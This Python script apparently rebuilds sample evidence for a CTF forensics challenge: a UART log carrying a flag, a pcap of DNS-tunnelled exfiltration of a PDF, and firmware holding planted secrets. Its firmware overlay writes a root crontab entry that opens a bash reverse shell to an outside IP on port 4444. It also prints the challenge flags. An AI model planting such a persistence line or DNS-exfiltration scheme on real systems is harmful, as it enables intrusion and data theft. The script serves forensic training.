"""Re-creates small sample files with the same structure as the CTF evidence, so the solving scripts can be shown running.
These are NOT the original challenge files. Values (flags, offsets, chunk count, settings) come from my solve notes.
usage: build_samples.py <outdir>"""
import sys, os, struct, zlib, base64, gzip, io, tarfile
out = sys.argv[1]; os.makedirs(out, exist_ok=True)
FLAG_UART = 'ECSC_AL{d88cf314e7c948bcabfcc4d80e9ef2aa}'
FLAG_DNS = 'ECSC_AL{6acdd7898b9244c5b0675c812dcf8536}'
# 1) UART: the line that carried the flag
open(f'{out}/uart_boot.log', 'w').write('[ERROR] Corrupted bytes: ' + ', '.join('0x%02X' % b for b in FLAG_UART.encode()) + '\n')
# 2) DNS exfiltration pcap: 74 chunks, a PDF split into base64 labels
lines = [b'BT /F1 12 Tf 72 740 Td (SCADA historian export) Tj ET', b'BT /F1 12 Tf 72 720 Td (' + FLAG_DNS.encode() + b') Tj ET']
import random
rng = random.Random(5)
table = '\n'.join('P%02d,%.3f,%.3f,%.2f' % (rng.randint(1, 40), rng.random() * 9, rng.random() * 400, rng.random() * 99) for _ in range(420))
content = zlib.compress(b'\n'.join(lines) + b'\n' + table.encode())
pdf = b'%PDF-1.4\n1 0 obj\n<< /Length ' + str(len(content)).encode() + b' /Filter /FlateDecode >>\nstream\n' + content + b'\nendstream\nendobj\ntrailer\n<< /Root 1 0 R >>\n%%EOF\n'
b64 = base64.urlsafe_b64encode(pdf).decode().rstrip('=')
N = 74; cut = [len(b64) * i // N for i in range(N + 1)]; parts = [b64[cut[i]:cut[i + 1]] for i in range(N)]
def dnsq(name, txid):
    q = b''.join(bytes([len(l)]) + l.encode() for l in name.split('.')) + b'\0'
    return struct.pack('>HHHHHH', txid, 0x0100, 1, 0, 0, 0) + q + struct.pack('>HH', 1, 1)
def pkt(payload, sport, i):
    udp = struct.pack('>HHHH', sport, 53, 8 + len(payload), 0) + payload
    ip = struct.pack('>BBHHHBBH4s4s', 0x45, 0, 20 + len(udp), i, 0, 64, 17, 0, bytes([10, 20, 0, 15]), bytes([10, 20, 0, 2]))
    return bytes.fromhex('020000000002') + bytes.fromhex('020000000015') + b'\x08\x00' + ip + udp
recs = []; t = 1700000000
for i, p in enumerate(parts):
    h = len(p) // 2
    recs.append(pkt(dnsq(f'{i}.{p[:h]}.{p[h:]}.exfil.ruhrscada-cdn.de', 1000 + i), 40000 + i, i))
    if i % 25 == 0: recs.append(pkt(dnsq('ntp.ruhrscada.local', 5000 + i), 41000 + i, 900 + i))
with open(f'{out}/exfil.pcap', 'wb') as f:
    f.write(struct.pack('<IHHiIII', 0xa1b2c3d4, 2, 4, 0, 0, 65535, 1))
    for i, r in enumerate(recs): f.write(struct.pack('<IIII', t + i, 0, len(r), len(r)) + r)
# 3) firmware: 64 byte header, gzip stream at 0xa0 (OS base) and at 0x85f (active overlay), rest padding
def tgz(files):
    b = io.BytesIO()
    with tarfile.open(fileobj=b, mode='w') as tf:
        for n, c in files.items():
            ti = tarfile.TarInfo(n); ti.size = len(c.encode()); tf.addfile(ti, io.BytesIO(c.encode()))
    return gzip.compress(b.getvalue(), mtime=0)
base = tgz({'etc/os-release': 'NAME="RuhrOS"\nVERSION="4.2.1"\n', 'etc/kernel-version': '5.15.167\n', 'etc/shadow': 'root:*:19000:0:99999:7:::\n'})
overlay = tgz({'etc/shadow': 'root:$6$Ruhrt4lsp3$mX8n' + 'x' * 82 + ':19700:0:99999:7:::\n',
               'etc/ppp/chap-secrets': 'rkag-rtu07 * "password" *\n',
               'etc/config/wireless': 'config wifi-iface\n\toption ssid RUHR-RTU07-HMI\n\toption key ruhr-talsperre-rtu07-secure\n',
               'etc/config/firewall': 'redirect 3307\nredirect 8443\nredirect 9090\n',
               'etc/crontabs/root': '* * * * * /bin/sh -c "sh -i >& /dev/tcp/185.220.101.45/4444 0>&1"\n'})
fw = bytearray(b'\xff' * (8 * 1024 * 1024)); fw[0:6] = b'RUHRFW'; fw[0xa0:0xa0 + len(base)] = base; fw[0x85f:0x85f + len(overlay)] = overlay
open(f'{out}/rtu07_flash.bin', 'wb').write(fw)
print('samples written to', out)
